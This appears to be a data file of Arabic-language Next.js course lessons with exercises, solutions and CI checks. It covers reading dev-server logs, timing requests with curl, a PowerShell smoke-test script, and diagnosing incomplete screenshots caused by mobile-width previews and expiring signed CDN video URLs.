            { lvl: 'تطبيق', t: R`**بيانات حقيقية:** خد [[.next/dev/logs/next-development.log]] من مشروعك بعد شوية تجارب، واكتب أمر (بـ [[grep]] أو [[node -e]] أو [[jq]] لو عندك) بيطبع آخر ٣ أخطاء: الوقت، والمصدر ([[Server]] أو [[Browser]])، وأول سطر من الرسالة.`, done: R`الأمر بيطبع ٣ سطور كل واحد فيه [[timestamp]] و [[Server]] أو [[Browser]] وأول سطر من الخطأ، وبيتغيّر لو عملت خطأ جديد وشغّلته تاني.`, sol: R`~~~js lastlog.cjs
const fs = require("fs");
const lines = fs.readFileSync(".next/dev/logs/next-development.log", "utf8").trim().split("\n");
const errors = lines.map(l => JSON.parse(l))
  .filter(e => e.level === "ERROR" && !e.message.startsWith("[browser]"))
  .slice(-3);
for (const e of errors) console.log(e.timestamp, e.source, e.message.split("\n")[0]);
~~~
~~~bash
node lastlog.cjs
~~~

كل سطر في الملف JSON لوحده، فـ [[split("\n")]] ثم [[JSON.parse]] لكل سطر. و [[.filter]] الأخطاء بس، و [[.slice(-3)]] آخر ٣. و [[message.split("\n")[0]]] أول سطر، لأن الرسالة فيها stack وكود.

**فخ:** خطأ المتصفح بيتكتب **مرتين** في اللوج: مرة [[Browser]]، ومرة [[Server]] بادئة [[[browser]]]، لأن السيرفر بيطبعه عنده. فالفلتر بيشيل التكرار، ومن غيره هتشوف نفس الخطأ.

و [[timestamp]] هنا وقت من بداية السيرفر، مش ساعة ([[00:00:05.495]]).

الغلطة: تعمل [[grep ERROR]] على الملف. هيطبع أسطر JSON طويلة فيها stack كله. وفي Next 16 الملف بيتمسح مع [[rm -rf .next]].

اتشغّل على Next 16.4 حقيقي، بخطأ سيرفر وخطأ متصفح:

~~~text الناتج
00:00:04.229 Server ⨯ Error: server side boom
00:00:05.495 Browser browser side boom
00:00:05.503 Browser browser side boom
~~~` },
            { lvl: 'تحدي', t: R`**قارن وقيس:** على صفحة واحدة، قيس [[time_total]] لأول طلب بعد ما تشغّل السيرفر، وبعدين ٥ طلبات ورا بعض، وبعدين بعد ما تعدّل الصفحة. اطبع جدول بـ [[curl -w]] واشرح ليه الأول مختلف.`, done: R`عندك ٧ أرقام: الأول أكبر بكتير، والـ ٥ قريبين من بعض، واللي بعد التعديل أكبر شوية، وكاتب سبب كل واحد في جملة (build أول طلب، كاش، recompile).`, sol: R`~~~bash
t() { curl -s -o /dev/null -w '%{http_code} %{time_total}\n' http://localhost:3104/menu; }
t                                   # أول طلب بعد تشغيل السيرفر
for i in 1 2 3 4 5; do t; done      # 5 ورا بعض
# عدّل app/menu/page.js واحفظ
t
~~~

| الطلب | الوقت | السبب |
|---|---|---|
| الأول | ١٫٧٥ ثانية | Next بيعمل compile للصفحة أول مرة تتطلب، مش وقت التشغيل |
| الـ ٥ | ٠٫٠٣–٠٫٠٥ | الصفحة متبنية في الذاكرة، فمفيش غير الـ render |
| بعد التعديل | ٠٫٠٦ | compile للملف اللي اتغيّر بس |

عشان كده الرقم الأول مش بيقول إن السيرفر بطيء. ده اسمه cold start. وفي الإنتاج، [[next build]] بيبني مسبقًا، فمش موجود. ولو هتقيس أداء، ارمي أول طلب.

الغلطة: تقيس مرة واحدة بعد التشغيل، فتاخد رقم ٥٠ مرة أكبر من الحقيقي. أو تقيس على [[next dev]] أصلًا وتحكم على الإنتاج.

و [[time_total]] بالثواني.

~~~text الناتج
الأول     200 1.751145
1         200 0.044765
2         200 0.045820
3         200 0.037890
4         200 0.032919
5         200 0.030187
بعد التعديل   200 0.060904
اللي بعده     200 0.038023
~~~` },
            { lvl: 'تحدي', t: R`**ابني:** نفس [[smoke.sh]] بس PowerShell: [[Start-Process]] بـ [[-RedirectStandardOutput]] و [[-RedirectStandardError]] (لازم ملفين مختلفين)، وحلقة [[while]] بعدّاد على **الملفين**، و [[curl.exe -w]]، و [[Stop-Process]] في الآخر. اختبره والبورت مشغول وشوف أنهي ملف فيه الخطأ.`, done: R`السكربت بيشتغل في 7 و 5.1، والبورت مشغول بيخرج برسالة فيها السطر اللي جه من ملف الـ stderr، ومن غير مشكلة بيطبع [[200]].`, sol: R`~~~powershell smoke.ps1
param([int]$Port = 3100)
$out = "dev.out.log"; $err = "dev.err.log"
Remove-Item $out, $err -ErrorAction SilentlyContinue
$p = Start-Process -FilePath "node" -ArgumentList "node_modules/next/dist/bin/next", "dev", "-p", $Port $__bt
  -RedirectStandardOutput $out -RedirectStandardError $err -PassThru -NoNewWindow
$ready = 0
$fail = $null
for ($n = 0; $n -lt 60; $n++) {
  $text = (Get-Content $out, $err -Raw -ErrorAction SilentlyContinue) -join "$__btn"
  if ($text -match "EADDRINUSE") { $fail = "port in use"; break }
  if ($text -match "Ready in") { $ready++ }
  if ($ready -ge 4) { break }          # the listen error comes a few seconds after Ready
  Start-Sleep -Seconds 1
}
if ($fail -or $ready -lt 4) {
  Write-Output "FAIL: $fail"
  Get-Content $out, $err -ErrorAction SilentlyContinue | Select-String -Pattern "EADDRINUSE" | Select-Object -First 1 | ForEach-Object { $_.Line }
  taskkill /F /T /PID $p.Id 2>$null | Out-Null
  exit 1
}
$code = curl.exe -s -o NUL -m 60 -w "%{http_code}" "http://localhost:$Port/"
Write-Output "/ $code"
taskkill /F /T /PID $p.Id 2>$null | Out-Null
if ($code -eq "200") { exit 0 } else { exit 1 }
~~~

- [[Start-Process -PassThru]]: بيرجّع object فيه الـ [[Id]]، زي [[$!]].
- [[-RedirectStandardOutput]] و [[-RedirectStandardError]]: لازم ملفين مختلفين. PowerShell بيرفض ملف واحد، ودي الفرق عن [[2>&1]].
- [[for ($n ...)]]: حلقة بعدّاد على الملفين، و [[-ErrorAction SilentlyContinue]] لأن الملف ممكن لسه مش موجود.
- [[curl.exe]] بالـ [[.exe]]: في 5.1 [[curl]] alias.
- [[taskkill /T]]: [[Stop-Process]] بيقفل العملية دي بس، و Next بيشغّل عملية ابن. فلو قفلت الأب بس، البورت هيفضل مشغول.

**فخ وقعنا فيه:** أول نسخة كانت تفحص [[Ready in]] الأول. Next بيطبع [[Ready in]] والبورت لسه مش اتربط، فالسكربت طبع [[/ 000]] من غير سبب. و EADDRINUSE جاي بعدها بثواني. عشان كده بنستنى ٤ لفات بعد [[Ready]]. ولو السيرفر اللي ماسك البورت رد [[200]]، هتفتكر إن كله تمام، فالفحص قبل [[curl]] ضروري.

~~~text الناتج (نفس السكربت في 5.1 و 7.6)
البورت مشغول:
FAIL: port in use
Error: listen EADDRINUSE: address already in use :::3101      ← من dev.err.log
exit 1

من غير مشكلة:
/ 200
exit 0
بعد الخروج: 0 عمليات node باقية
~~~` },
          ],
          ci: [
            { os: [R`ubuntu`, R`macos`, R`windows`], sh: R`bash`, run: R`cat > dev.js <<'EOF'
const http = require("http");
console.log("starting...");
setTimeout(() => {
  http.createServer((q, s) => {
    if (q.url === "/") { s.writeHead(307, { Location: "/ar" }); return s.end(); }
    if (q.url === "/fr") { console.error("\x1b[31m⨯ Error: missing dictionary: fr\x1b[39m"); s.writeHead(500); return s.end("err"); }
    s.end(q.url === "/en" ? "<h1>We build stores</h1><a>Services</a>" : "<h1>ar</h1>");
  }).listen(18940, "127.0.0.1", () => console.log("\x1b[32m✓\x1b[39m Ready in 12ms"));
}, 1500);
EOF
node dev.js > dev.log 2>&1 &
PID=$!
for i in $(seq 1 20); do grep -aqE "Ready in|Error" dev.log && break; sleep 1; done; grep -aq "Ready in" dev.log && echo "ready"
curl -s -o /dev/null -w "HTTP: %{http_code}\n" http://127.0.0.1:18940/ar
curl -s http://127.0.0.1:18940/en | grep -oE "(We build|Services)" | sort -u
curl -s -o /dev/null -w "ROOT: %{http_code} -> %{redirect_url}\n" http://127.0.0.1:18940/
curl -sL -o /dev/null -w "FINAL: %{http_code} redirects=%{num_redirects}\n" http://127.0.0.1:18940/
curl -s -o /dev/null -w "FR: %{http_code}\n" http://127.0.0.1:18940/fr
sleep 1
grep -aiE "error|⨯" dev.log | sed -E 's/\x1b\[([0-9;]*)m//g' | tail -1
kill $PID; wait $PID 2>/dev/null; sleep 1`, expect: [R`ready`, R`HTTP: 200`, R`Services`, R`We build`, R`ROOT: 307 -> http://127.0.0.1:18940/ar`, R`FINAL: 200 redirects=1`, R`FR: 500`, R`⨯ Error: missing dictionary: fr`] },
            { os: [R`ubuntu`, R`windows`], sh: R`bash`, run: R`echo 'still starting' > dev.log
timeout 2 bash -c 'until grep -aqE "Ready in|Error" dev.log; do sleep 1; done'; echo "timeout-exit=$?"`, expect: [R`timeout-exit=124`] },
          ],
        },
        {
          cmd: "اللقطة ناقصة: 591px وفيديو مؤقت",
          title: "«الـ screenshot مش واضح والصور ناقصة»: المعاينة كانت بعرض موبايل، والفيديو من رابط مؤقت",
          desc: R`صورة الصفحة طالعة ناقصة: مفيش فيديو في الـ hero، والمعرض اختفى. قبل ما تصلّح أي CSS، اسأل سؤالين بالترتيب: (١) **اللقطة اتاخدت بعرض كام؟** معاينة بعرض 591px بتشتغل عليها قواعد الموبايل ([[max-width: 767px]])، فالحاجات اللي بتستخبى على الموبايل هتستخبى. صوّر بـ 1440 الأول. (٢) **الفيديو جاي منين؟** لو رابط خارجي مؤقت (CDN برابط موقّع، أو رابط مولّد من أداة AI)، افحصه بـ [[curl -sI]]: [[200]] أو [[206]] تمام، [[403]] يبقى انتهى.

وفي تاب Network هتلاقي [[net::ERR_ABORTED]] على طلبات الفيديو حتى وهو شغّال: ده طبيعي (المتصفح بيلغي طلب ويطلب حتة تانية من الملف بـ [[Range]])، والحكم الحقيقي [[readyState]] (4 = جاهز). والحل الدائم: نزّل الفيديو عندك ([[curl -o public/hero.mp4]]) واربطه [[/hero.mp4]]، وصغّره، ومتحمّلوش على الموبايل لو مستخبي.`,
          example: R`curl -sI --max-time 20 "$VIDEO_URL" | head -20
curl -s -r 0-1 -o /dev/null -w "range: %{http_code} %{size_download}\n" "$VIDEO_URL"
curl -s --max-time 120 -o public/hero.mp4 "$VIDEO_URL" && file public/hero.mp4
ffmpeg -i public/hero.mp4 -c copy -movflags +faststart public/hero-fast.mp4
node shot.js 1440 http://localhost:3000/ hero-1440.png
# في Console المتصفح:
document.querySelectorAll("video").forEach(v => console.log(v.currentSrc.split("?")[0], v.readyState, v.networkState, v.error && v.error.code))`,
          lines: [
            R`اطلب الـ headers بس ([[-I]] = طلب [[HEAD]]) من غير شريط ([[-s]])، و [[--max-time 20]] متستناش أكتر من ٢٠ ثانية. أول سطر فيه الكود ([[200]] أو [[403]])، وتحته [[Content-Type]] و [[Content-Length]] و [[Accept-Ranges]].`,
            R`اطلب أول ٢ بايت بس ([[-r 0-1]]). لو رد [[206]] و [[2]]، السيرفر بيدعم الطلب بالحتت (Range)، وده اللي المتصفح محتاجه عشان يقدّم ويأخّر في الفيديو.`,
            R`نزّل الملف عندك في [[public/]] (وهو لسه شغّال)، و [[&&]] لو نجح افحص نوعه بـ [[file]]: لازم يقول [[ISO Media, MP4]] مش HTML أو XML (صفحة خطأ اتحفظت بامتداد mp4).`,
            R`انقل جزء الفهرس ([[moov]]) لأول الملف من غير ما تعيد الضغط ([[-c copy]])، فالمتصفح يبدأ التشغيل من أول حتة بدل ما يروح لآخر الملف الأول.`,
            R`صوّر الصفحة بعرض 1440 بسكربت Playwright (اللي في الشرح). ده العرض اللي بيوري تخطيط الديسكتوب.`,
            R`في Console: لكل [[<video>]] اطبع الرابط من غير الـ query، و [[readyState]] (4 = عنده داتا كفاية يشتغل)، و [[networkState]] (3 = ملقاش مصدر)، وكود الخطأ لو فيه (4 = المصدر مرفوض).`,
          ],
          try: R`ابني المعمل اللي في الشرح (صفحة فيها hero بفيديو، و «CDN» صغير بيرد [[403]] بعد وقت معيّن). صوّر الصفحة بعرض 591 و 1440 وقارن. وبعدين خلّي الرابط ينتهي وصوّر تاني، واقرا [[readyState]] و [[curl -sI]]. وفي الآخر نزّل الفيديو في [[public/]] واتأكد إن الصفحة شغّالة من غير الـ CDN.`,
          flag: "term",
          teach: R`## العَرَض

حد بعتلك (أو أداة بتاخد لقطات أوتوماتيك) صورة من الموقع: «الـ screenshot مش واضح، والصور ناقصة». الـ hero فاضي (مربع أسود أو مفيش خالص)، والمعرض اللي تحته مش موجود. وعلى جهازك الموقع شكله سليم.

---

## المعمل

صفحة فيها hero بعمودين: كلام وفيديو (عنصرين [[<video>]] فوق بعض لعمل crossfade، والاتنين بنفس الرابط)، وتحتها معرض صور. وعلى الموبايل الفيديو والمعرض بيستخبوا:

~~~css
.hero { display: grid; grid-template-columns: 1fr 1fr; }
@media (max-width: 767px) {
  .hero { grid-template-columns: 1fr; }
  .media, .gallery { display: none; }
}
~~~

والفيديو جاي من «CDN» عملناه بـ Node على [[127.0.0.1:8932]] بيحاكي الرابط الموقّع: [[/media/hero.mp4?Expires=<وقت>&Signature=...]]، وبعد [[Expires]] بيرد [[403]]. (ده محاكاة لسلوك الروابط الموقّعة، والنص بالظبط بيختلف من خدمة للتانية.) والفيديو ملف MP4 حجمه 15,070,719 بايت (حوالي ١٥ ميجا، زي الـ ١٦ في الحالة الأصلية)، اتعمل بـ [[ffmpeg]] 9.0.2. واللقطات بـ Playwright 1.64.1 (باكدج [[playwright-core]]) على Chrome 156 المتسطب على الجهاز، على ويندوز 11.

~~~js shot.js
const { chromium } = require("playwright-core");
const [w, url, out] = process.argv.slice(2);
(async () => {
  const browser = await chromium.launch({ channel: "chrome" });
  const page = await browser.newPage({ viewport: { width: +w, height: 900 } });
  page.on("requestfailed", r => console.log("FAILED", r.failure().errorText));
  page.on("response", r => { if (r.url().includes("hero.mp4")) console.log("RESP", r.status(), r.request().headers().range || "-"); });
  await page.goto(url);
  await page.waitForTimeout(4000);
  console.log(await page.evaluate(() => JSON.stringify({
    media: getComputedStyle(document.querySelector(".media")).display,
    videos: [...document.querySelectorAll("video")].map(v => v.readyState),
  })));
  await page.screenshot({ path: out });
  await browser.close();
})();
~~~

- [[channel: "chrome"]]: استخدم Chrome المتسطب على الجهاز بدل ما Playwright ينزّل متصفح خاص بيه (مفيش [[npx playwright install]]).
- [[viewport]]: عرض وطول الصفحة. ده اللي بتشوفه الـ media queries.
- [[requestfailed]] و [[response]]: اطبع كل طلب فشل وسببه، وكل رد للفيديو بكوده والـ [[Range]] اللي اتطلب.
- [[waitForTimeout(4000)]]: ٤ ثواني عشان الفيديو يلحق يحمّل قبل اللقطة.

---

## ١. السؤال الأول: اللقطة اتاخدت بعرض كام؟

~~~text node shot.js 591 ... hero-591.png
{"media":"none", ...}
~~~

~~~text node shot.js 1440 ... hero-1440.png
{"media":"block", ...}
~~~

عرض المعاينة كان **591px**. 591 أقل من 767، فقاعدة الموبايل اشتغلت: الفيديو والمعرض [[display: none]]. «الصور ناقصة» مش bug، ده تصميم الموبايل. ولقطة 1440 فيها الاتنين.

وده بيحصل كتير مع: نافذة معاينة جوه IDE أو أداة، أو متصفح مش مكبّر، أو لقطة من موبايل. والـ media query بتشوف عرض الـ viewport (الصفحة نفسها) مش الشاشة. فأول حاجة: اعرف العرض ([[innerWidth]] في Console، أو حجم الصورة نفسها)، وصوّر بعرض ديسكتوب واضح (1440) قبل ما تحكم.

---

## ٢. السؤال التاني: الفيديو نفسه جاي منين؟

صورة 1440 فيها مكان الفيديو. بس لو كان مربع أسود، نروح للفيديو:

~~~text curl -sI --max-time 20 "$VIDEO_URL" | head -20   (والرابط لسه شغّال)
HTTP/1.1 200 OK
Content-Type: video/mp4
Accept-Ranges: bytes
Content-Length: 15070719
~~~

| السطر | معناه |
|---|---|
| [[200 OK]] | الملف موجود والرابط شغّال |
| [[Content-Type: video/mp4]] | نوعه فيديو فعلًا، مش صفحة خطأ |
| [[Accept-Ranges: bytes]] | بيقبل طلبات بالحتت ([[Range]])، فالمتصفح يقدر يقدّم ويأخّر |
| [[Content-Length: 15070719]] | ١٥ ميجا. ومع عنصرين [[<video>]] بنفس الرابط ممكن يتحمّل أكتر من مرة |

~~~text curl -s -r 0-1 -o /dev/null -w "range: %{http_code} %{size_download}\n" "$VIDEO_URL"
range: 206 2
~~~

[[206 Partial Content]] و ٢ بايت بالظبط: الـ Range شغّال.

### نفس الرابط بعد ما انتهى

~~~text curl -sI "$OLD_URL" | head -3
HTTP/1.1 403 Forbidden
Content-Type: application/xml
~~~

[[403]] والنوع [[application/xml]] (رسالة خطأ من الـ CDN، مش فيديو). وفي المتصفح:

~~~text shot.js بعد انتهاء الرابط
RESP 403 bytes=0-
RESP 403 bytes=0-
{"width":1440,"media":"block","videos":[{"readyState":0,"networkState":3,"error":4},{"readyState":0,"networkState":3,"error":4}]}
~~~

| الرقم | معناه (من مواصفة HTML) |
|---|---|
| [[readyState: 0]] | HAVE_NOTHING: مفيش ولا بايت يتعرض |
| [[networkState: 3]] | NETWORK_NO_SOURCE: ملقاش مصدر ينفع |
| [[error.code: 4]] | MEDIA_ERR_SRC_NOT_SUPPORTED: المصدر اترفض |
| [[readyState: 4]] | HAVE_ENOUGH_DATA: عنده كفاية يشتغل للآخر. ده اللي عايزه |

والصورة: مربع أسود مكان الفيديو. ده **السبب الحقيقي** في الحالة الأصلية: الفيديو كان رابط مولّد من أداة AI على CDN، ومعاه توقيع بينتهي. اشتغل يوم التسليم، ووقف بعدها.

---

## ٣. والـ [[net::ERR_ABORTED]] اللي في Network؟ (مش هو السبب)

والرابط **شغّال**، ده اللي ظهر:

~~~text node shot.js 1440 ... (والرابط شغّال)
RESP 206 bytes=0-
RESP 206 bytes=0-
FAILED net::ERR_ABORTED
FAILED net::ERR_ABORTED
RESP 206 bytes=15040512-
RESP 206 bytes=3145728-
{"media":"block","videos":[4,4]}
~~~

طلبين اتلغوا و [[readyState]] = 4 للاتنين: الفيديو شغّال. اللي حصل: كل عنصر [[<video>]] طلب الملف من أوله ([[bytes=0-]])، والمتصفح لقى إن «فهرس» الملف ([[moov]]) مش في الأول، فلغى الطلب وطلب آخر الملف ([[bytes=15040512-]]) يقرا الفهرس، وبعدين كمّل من النص. الإلغاء ده هو [[ERR_ABORTED]]. يعني **طبيعي** ومش علامة فشل، وفي الحالة الأصلية اتشاف على نسخة الـ crossfade التانية بالظبط.

وبعد ما نقلنا الفهرس لأول الملف:

~~~bash
ffmpeg -i hero.mp4 -c copy -movflags +faststart hero-fast.mp4
~~~

~~~text node shot.js 1440 ... (hero-fast)
RESP 206 bytes=0-
RESP 206 bytes=0-
FAILED net::ERR_ABORTED
{"media":"block","videos":[4,4]}
~~~

الطلب لآخر الملف اختفى، وفضل إلغاء واحد (العنصر التاني اكتفى باللي اتجاب). نفس الحجم (15,070,719) لأن [[-c copy]] مبيعيدش الضغط.

> والفخ العكسي: سيرفر **مبيدعمش** Range (بيرد [[200]] بالملف كله على أي طلب). جربناه بسيرفر Node بسيط: ٦ طلبات [[ERR_ABORTED]] وكل طلب [[200]] من الأول. الفيديو اشتغل في الآخر، بس بتحميل مكرر. عشان كده [[curl -r 0-1]] لازم يرجّع [[206]].

---

## ٤. الحل: الفيديو عندك

~~~bash
curl -s --max-time 120 -o public/hero.mp4 "$VIDEO_URL" && file public/hero.mp4
~~~

~~~text الناتج
public/hero.mp4: ISO Media, MP4 Base Media v1 [ISO 14496-12:2003]
~~~

| الحتة | ليه |
|---|---|
| [[--max-time 120]] | ١٥ ميجا على نت بطيء ممكن تاخد وقت، بس متعلّقش للأبد |
| [[-o public/hero.mp4]] | في Next، أي حاجة في [[public/]] بتتقدّم من [[/]]: الملف ده = [[/hero.mp4]] |
| [[file]] | اتأكد إنه فيديو. لو الرابط كان انتهى، [[curl -s]] هيحفظ رسالة الـ [[403]] (XML) باسم [[hero.mp4]] من غير ما يقول حاجة. ([[curl -f]] بيخرج بخطأ بدل ما يحفظ صفحة الخطأ) |

وبعدين في الكود [[src="/hero.mp4"]]. ونتأكد إن Next بيقدّمه صح:

~~~text curl -sI http://localhost:4311/hero.mp4
HTTP/1.1 200 OK
Accept-Ranges: bytes
Cache-Control: public, max-age=0
Content-Type: video/mp4
Content-Length: 15070719
~~~

و [[curl -r 0-1]] رجّع [[206 2]]. يعني Next 16.4 بيدعم Range للملفات في [[public/]].

### صغّره، ومتحمّلوش على الموبايل لو مستخبي

قسنا البايتات اللي الـ «CDN» بعتها في ٤ ثواني:

| الحالة | اتبعت |
|---|---|
| 1440، عنصرين [[<video>]] | 15.6 MB |
| 591، والفيديو [[display: none]] | **7.6 MB** (مستخبي واتحمّل برضه) |
| 591، و [[src]] بيتحط بس لو [[matchMedia("(min-width: 768px)").matches]] | 0 MB (ولا طلب) |

~~~js
if (matchMedia("(min-width: 768px)").matches)
  document.querySelectorAll(".media video").forEach(v => v.src = "/hero.mp4");
~~~

[[display: none]] مبيمنعش التحميل مع [[autoplay]]. [[matchMedia]] بيسأل نفس سؤال الـ media query من JavaScript، فالموبايل مش بيطلب حاجة.

وإعادة الضغط ([[ffmpeg -i hero.mp4 -c:v libx264 -crf 28 -preset veryfast -movflags +faststart -an hero-small.mp4]]) نزّلت الملف التجريبي من 15,070,719 لـ 3,510,238 بايت. الرقم ده لفيديو تجريبي (testsrc2)، والفيديو الحقيقي هيختلف، فقيس على ملفك. و [[-an]] بيشيل الصوت (hero [[muted]] أصلًا).

### وفي git؟

ملف ١٥ ميجا في الريبو بيتنسخ مع كل clone، وكل نسخة جديدة منه بتفضل في التاريخ للأبد. ملف أو اتنين مقبول. لو هيتغيّر كتير أو أكبر، [[git lfs]] (درس في تاب git) أو CDN **انت** اللي متحكم فيه (رابط ثابت مش موقّع بوقت).

---

## البدايل اللي اترفضت

| البديل | ليه لأ |
|---|---|
| تصلّح الـ CSS عشان المعرض يظهر في 591 | ده تصميم الموبايل المقصود. المشكلة في عرض اللقطة |
| تجدّد الرابط المؤقت وتحطه تاني | هينتهي تاني. أي أصل أساسي (hero، لوجو، خط) لازم يبقى عندك أو على رابط ثابت |
| تتجاهل الـ [[ERR_ABORTED]] كلها | لو الرابط بيرد [[403]] هتتجاهل السبب الحقيقي. افحص الكود و [[readyState]] |
| [[preload="none"]] على الموبايل | جربناه مع [[autoplay]] على 591: العنصرين طلبوا الفيديو برضه ([[autoplay]] بيغلب). [[matchMedia]] اتقاس ومطلبش حاجة |

## إزاي تتأكد إنها اتحلت

- لقطة 1440 فيها الفيديو، و [[readyState]] = 4 للعنصرين.
- [[grep -rnE "Expires=|Signature=|X-Amz" app components]] (أو اسم الدومين الخارجي) مبيطلّعش حاجة (جربناه على ملف فيه رابط موقّع: طلّع [[app/tmp.ts:1:...]]): مفيش أصل أساسي على رابط موقّع.
- [[curl -sI http://localhost:3000/hero.mp4]]: [[200]] و [[video/mp4]].

## إزاي متتكررش

- أي رابط فيه [[Expires]] أو [[Signature]] أو [[X-Amz-]] = مؤقت. نزّله أول ما تاخده.
- كل لقطة مكتوب جنبها العرض. وصوّر الاتنين: 390 و 1440.
- قدّر الحجم قبل ما تحط فيديو: [[Content-Length]] × عدد عناصر [[<video>]] اللي بتحمّله.

## الخلاصة

| السؤال | إزاي تعرف |
|---|---|
| ناقص عشان الموبايل؟ | عرض اللقطة أقل من الـ breakpoint. صوّر 1440 |
| الرابط شغّال؟ | [[curl -sI]]: [[200]] أو [[206]]. [[403]] = انتهى |
| الفيديو شغّال في الصفحة؟ | [[readyState]] = 4 |
| [[ERR_ABORTED]] مشكلة؟ | لو [[readyState]] = 4، لأ |
| الحل الدائم | [[curl -o public/hero.mp4]] و [[file]] و [[src="/hero.mp4"]] |`,
          deep: {
            why: R`الشكوى «اللقطة ناقصة» فيها مشكلتين مختلفتين خالص متلخبطين في بعض: واحدة مش مشكلة (عرض موبايل)، وواحدة مشكلة حقيقية هتكسر الموقع لكل الزوار (رابط بينتهي). من غير ترتيب، هتصلّح CSS سليم وتسيب الرابط اللي هيوقع.`,
            how: R`المتصفح بيحمّل الفيديو بطلبات [[Range]]: يبدأ بـ [[bytes=0-]]، ولو الفهرس ([[moov]]) في آخر الملف (الافتراضي في كتير من برامج التصدير) بيلغي ويطلب آخر الملف، فيظهر [[ERR_ABORTED]]. و [[-movflags +faststart]] بيحط الفهرس في الأول. والروابط الموقّعة (signed URLs) بيبقى فيها وقت انتهاء وتوقيع محسوب على الرابط والوقت، فالـ CDN بيرفض بعد الوقت ([[403]]) ومينفعش تغيّر الوقت من غير ما التوقيع يبوظ. و [[display: none]] بيخفي الرسم بس، مش بيلغي تحميل عنصر [[<video autoplay>]].`,
            when: R`أي لقطة شاشة جاية من أداة أو زميل أو CI، وأي مرة تستخدم صورة أو فيديو من رابط خارجي (أداة AI، أو S3 أو CloudFront موقّع، أو Google Drive). وقبل أي تسليم: دوّر في الكود على روابط مؤقتة.`,
            mistakes: R`تصلّح CSS على لقطة 591 فتكسر الموبايل. تفتكر [[ERR_ABORTED]] هو السبب وتسيب الـ [[403]]. تنزّل الفيديو بـ [[curl -s]] بعد ما الرابط انتهى فتحفظ XML باسم mp4. عنصرين [[<video>]] بنفس الملف الكبير من غير ما تحسب الحجم. [[display: none]] وتفتكر الموبايل مش بيحمّل. وتحط ملفات كبيرة كتير في git من غير ما تفكر في LFS.`
          },
          sol: R`لقطة 591: الفيديو والمعرض مش موجودين ([[media: none]])، و 1440: موجودين. والرابط شغّال: [[curl -sI]] بيرد [[200]] و [[video/mp4]]، و [[readyState]] = 4، وفي Network طلبين [[ERR_ABORTED]] وده طبيعي.

بعد ما الرابط ينتهي: [[curl -sI]] بيرد [[403 Forbidden]] و [[application/xml]]، و [[readyState]] = 0 و [[networkState]] = 3 و [[error.code]] = 4، ولقطة 1440 فيها مربع أسود.

بعد [[curl -s --max-time 120 -o public/hero.mp4 "$VIDEO_URL"]] (والرابط لسه شغّال) و [[src="/hero.mp4"]]: [[file]] بيقول [[ISO Media, MP4]]، و [[curl -sI localhost:3000/hero.mp4]] بيرد [[200]] و [[Accept-Ranges: bytes]]، والفيديو شغّال حتى والـ CDN مقفول.`,
          practice: [
            { lvl: 'سريع', t: R`**اقرا وتوقّع:** صفحة فيها [[@media (max-width: 767px) { .gallery { display: none } }]]. لقطة اتاخدت بعرض 591، وتانية 768، وتالتة 767. المعرض هيظهر في أنهي لقطة؟ وبعدين صوّر التلاتة واتأكد.`, done: R`كتبت إنه هيظهر في 768 بس، والتلات لقطات أكدت (أو [[getComputedStyle]] رجّع [[none]] في 591 و 767 و [[grid]] أو [[block]] في 768).`, sol: R`~~~css
.hero { display: grid; grid-template-columns: 1fr 1fr }
@media (max-width: 767px) {
  .hero { grid-template-columns: 1fr }
  .media, .gallery { display: none }
}
~~~
~~~js shot.js
const { chromium } = require("playwright-core");
(async () => {
  const browser = await chromium.launch({ channel: "chrome" });
  for (const w of [591, 767, 768]) {
    const page = await browser.newPage({ viewport: { width: w, height: 900 } });
    await page.goto("http://127.0.0.1:8976/");
    console.log(w, await page.evaluate(() => getComputedStyle(document.querySelector(".gallery")).display));
    await page.screenshot({ path: "g" + w + ".png" });
    await page.close();
  }
  await browser.close();
})();
~~~

**التوقع:** المعرض هيظهر في 768 بس.

[[max-width: 767px]] معناها «لحد ٧٦٧ بما فيها»، فالقاعدة شغالة في 591 و 767، وبتتوقف عند 768. دي الحافة: عرض 767 لسه تحت القاعدة.

و 591 هو عرض لقطة تليفون أو preview، ولذلك العنصر مش ظاهر والموقع سليم. والمشكلة في القياس مش في الموقع.

الغلطة: تكتب [[max-width: 768px]] و [[min-width: 768px]] مع بعض، فعند 768 الاتنين يشتغلوا. خلي الفرق ١.

~~~text الناتج
591 none
767 none
768 block
~~~` },
            { lvl: 'تطبيق', t: R`**ابني:** «CDN» صغير بـ Node بيقدّم ملف فيديو برابط فيه [[?Expires=]] ويرد [[403]] بعده، ويدعم [[Range]]. اختبره بـ [[curl -sI]] و [[curl -r 0-1]] قبل وبعد الانتهاء.`, done: R`قبل الانتهاء: [[200]] و [[Accept-Ranges: bytes]]، و [[-r 0-1]] بيرد [[206]] و [[2]] بايت. بعده: [[403]] للاتنين.`, sol: R`~~~js cdn.mjs
import http from "node:http";
import fs from "node:fs";
import crypto from "node:crypto";
const FILE = "plain.mp4", SECRET = "lab";
const sign = (p, exp) => crypto.createHmac("sha256", SECRET).update(p + exp).digest("hex").slice(0, 16);
const expired = '<?xml version="1.0"?><Error><Code>AccessDenied</Code><Message>Request has expired</Message></Error>';
http.createServer((q, s) => {
  const u = new URL(q.url, "http://x");
  const exp = +u.searchParams.get("Expires");
  if (!exp || Date.now() / 1000 > exp || u.searchParams.get("Signature") !== sign(u.pathname, exp)) {
    s.writeHead(403, { "Content-Type": "application/xml" });
    return s.end(expired);
  }
  const size = fs.statSync(FILE).size;
  const m = (q.headers.range || "").match(/bytes=(\d+)-(\d*)/);
  if (m) {
    const a = +m[1], b = m[2] ? +m[2] : size - 1;
    s.writeHead(206, { "Content-Type": "video/mp4", "Accept-Ranges": "bytes", "Content-Range": $__btbytes $__{a}-$__{b}/$__{size}$__bt, "Content-Length": b - a + 1 });
    return fs.createReadStream(FILE, { start: a, end: b }).pipe(s);
  }
  s.writeHead(200, { "Content-Type": "video/mp4", "Accept-Ranges": "bytes", "Content-Length": size });
  if (q.method === "HEAD") return s.end();
  fs.createReadStream(FILE).pipe(s);
}).listen(8976, "127.0.0.1");
~~~
~~~bash
curl -sI "$GOOD"
curl -s -r 0-1 -o /dev/null -w '%{http_code} %{size_download}\n' "$GOOD"
curl -sI "$BAD"
curl -s -r 0-1 -o /dev/null -w '%{http_code} %{size_download}\n' "$BAD"
~~~

- [[Expires]] رقم Unix، و [[Signature]] HMAC للمسار والوقت. والتوقيع عشان محدش يغيّر الوقت في الرابط.
- [[Range]]: الفيديو بيتحمّل حتت. لازم [[206]] و [[Content-Range]]، ومن غيره المتصفح مش هيقدر يتنقل جوه الفيديو.
- [[bytes=0-1]] = البايت الأول والتاني، فـ [[size_download]] = 2.
